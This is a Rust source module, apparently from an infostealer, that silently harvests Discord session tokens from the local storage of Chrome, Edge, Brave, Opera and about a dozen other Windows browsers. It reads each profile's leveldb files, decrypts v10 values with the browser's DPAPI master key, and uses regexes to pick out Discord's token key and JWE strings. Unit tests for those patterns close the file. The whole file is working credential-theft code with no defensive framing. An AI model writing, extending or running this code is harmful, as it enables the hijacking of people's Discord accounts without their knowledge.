// Web browser Discord token extraction (silent leveldb pass only).
//
// Discord's web session token lives in the browser's localStorage
// (Chromium: Local Storage/leveldb). We read the leveldb files, try to
// decrypt any v10-encrypted values with the browser's own DPAPI master key,
// and also pick up plain token-shaped strings (e.g. JWE "eyJ..." values).
//
// Browsers whose "User Data" lives in %LOCALAPPDATA% (all Chromium ones) and
// the Opera family, which lives in %APPDATA%.

use crate::decrypt;
use crate::utils;
use base64::Engine;
use std::path::{Path, PathBuf};

/// (label, env var, subpath under that env var)
struct Browser {
    label: &'static str,
    env: &'static str,
    sub: &'static str,
}

/// The Chromium browsers we know about.
const BROWSERS: &[Browser] = &[
    Browser { label: "Chrome", env: "LOCALAPPDATA", sub: "Google/Chrome/User Data" },
    Browser { label: "Edge", env: "LOCALAPPDATA", sub: "Microsoft/Edge/User Data" },
    Browser { label: "Brave", env: "LOCALAPPDATA", sub: "BraveSoftware/Brave-Browser/User Data" },
    Browser { label: "Vivaldi", env: "LOCALAPPDATA", sub: "Vivaldi/User Data" },
    Browser { label: "Yandex", env: "LOCALAPPDATA", sub: "Yandex/YandexBrowser/User Data" },
    Browser { label: "Slimjet", env: "LOCALAPPDATA", sub: "Slimjet/User Data" },
    Browser { label: "CentBrowser", env: "LOCALAPPDATA", sub: "CentBrowser/User Data" },
    Browser { label: "Comodo Dragon", env: "LOCALAPPDATA", sub: "Comodo/Dragon/User Data" },
    Browser { label: "Iridium", env: "LOCALAPPDATA", sub: "Iridium/User Data" },
    Browser { label: "UCBrowser", env: "LOCALAPPDATA", sub: "UCBrowser/User Data" },
    Browser { label: "CryptoTab", env: "LOCALAPPDATA", sub: "CryptoTab Browser/User Data" },
    // %APPDATA% – Opera family does not use "User Data"
    Browser { label: "Opera", env: "APPDATA", sub: "Opera Software/Opera Stable" },
    Browser { label: "Opera GX", env: "APPDATA", sub: "Opera Software/Opera GX Stable" },
    Browser { label: "Opera Beta", env: "APPDATA", sub: "Opera Software/Opera Beta" },
    Browser { label: "Opera Dev", env: "APPDATA", sub: "Opera Software/Opera Developer" },
];

fn user_data_dir(b: &Browser) -> Option<PathBuf> {
    let env = std::env::var(b.env).ok()?;
    let mut p = PathBuf::from(env);
    for part in b.sub.split('/') {
        p.push(part);
    }
    if p.exists() {
        Some(p)
    } else {
        None
    }
}

/// Find every profile dir under a User Data directory (Default, Profile 1, …).
fn profile_dirs(user_data: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Ok(entries) = std::fs::read_dir(user_data) {
        for e in entries.flatten() {
            let path = e.path();
            if path.is_dir() && path.join("Local Storage").is_dir() {
                out.push(path);
            }
        }
    }
    out
}

/// Silent leveldb pass: read leveldb, decrypt, filter for token-shaped values.
fn from_leveldb(user_data: &Path) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    for profile in profile_dirs(user_data) {
        let local_state = user_data.join("Local State");
        let master_key = match decrypt::load_master_key(&local_state) {
            Some(k) => k,
            None => continue,
        };
        let leveldb = profile.join("Local Storage").join("leveldb");
        for file in crate::discord::leveldb_files(&leveldb) {
            let bytes = match utils::read_file_bytes(&file) {
                Some(b) => b,
                None => continue,
            };
            let text = String::from_utf8_lossy(&bytes).into_owned();
            // (a) v10-encrypted values: base64(AES-GCM), decrypt with master key.
            for value in find_encrypted_values(&text) {
                let raw = match base64::engine::general_purpose::STANDARD.decode(&value) {
                    Ok(r) => r,
                    Err(_) => continue,
                };
                if let Some(plain) = decrypt::decrypt_value(&master_key, &raw) {
                    if crate::discord::looks_like_token(&plain) && !found.contains(&plain) {
                        found.push(plain);
                    }
                }
            }
            // (b) Plain values: some web apps store the token directly
            //     (e.g. Discord's JWE "eyJhbGciOiJkaXIi..." in localStorage).
            for m in find_plain_tokens(&text) {
                if crate::discord::looks_like_token(&m) && !found.contains(&m) {
                    found.push(m);
                }
            }
        }
    }
    found
}

/// Pull base64 blobs out of raw leveldb text.
fn find_encrypted_values(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    // Primary key: the real localStorage key used by the Discord web app.
    let re_primary = regex::Regex::new(r"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)").unwrap();
    for m in re_primary.captures_iter(text) {
        if let Some(v) = m.get(1) {
            out.push(v.as_str().to_string());
        }
    }
    // Fallback: any base64 blob immediately following a "discord.com" origin
    // marker. In leveldb the key (origin + name) and the value are stored
    // contiguously, so a discord.com marker near a long base64 string is a
    // strong signal.
    let re_fallback = regex::Regex::new(r"discord\.com.{0,200}?([A-Za-z0-9+/]{40,}={0,2})").unwrap();
    for m in re_fallback.captures_iter(text) {
        if let Some(v) = m.get(1) {
            let s = v.as_str().to_string();
            if !out.contains(&s) {
                out.push(s);
            }
        }
    }
    out
}

/// Find plain (non-encrypted) token-shaped strings in leveldb text.
fn find_plain_tokens(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let re = regex::Regex::new(r"(eyJ[A-Za-z0-9_-]{100,})").unwrap();
    for m in re.find_iter(text) {
        let s = m.as_str().to_string();
        if !out.contains(&s) {
            out.push(s);
        }
    }
    out
}

/// Public entry: scan all known browsers' leveldb for Discord tokens.
pub fn retrieve(localappdata: &Path, appdata: &Path) -> Vec<(String, String)> {
    let _ = localappdata;
    let _ = appdata;
    let mut results: Vec<(String, String)> = Vec::new();

    for b in BROWSERS {
        let user_data = match user_data_dir(b) {
            Some(p) => p,
            None => continue,
        };
        for t in from_leveldb(&user_data) {
            if !results.iter().any(|(_, v)| v == &t) {
                results.push((b.label.to_string(), t));
            }
        }
    }

    results
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn find_values_regex() {
        let text = r#""discord.com/dQw4w9WgXcQ:QUJDREVGR0hJSktMQUJDREVGR0hJSktMQUJDREVGRw==""#;
        let vals = find_encrypted_values(text);
        assert!(vals.contains(&"QUJDREVGR0hJSktMQUJDREVGR0hJSktMQUJDREVGRw==".to_string()));
    }

    #[test]
    fn plain_token_regex() {
        let jwe = "eyJhbGciOiJkaXIiLCJlbmMiOiJBMjU2R0NNIn0"
            .to_string()
            + &"x".repeat(100);
        let text = format!("{{\"sessionToken\":\"{}\"}}", jwe);
        let vals = find_plain_tokens(&text);
        assert!(!vals.is_empty());
        assert!(vals[0].starts_with("eyJ"));
    }
}
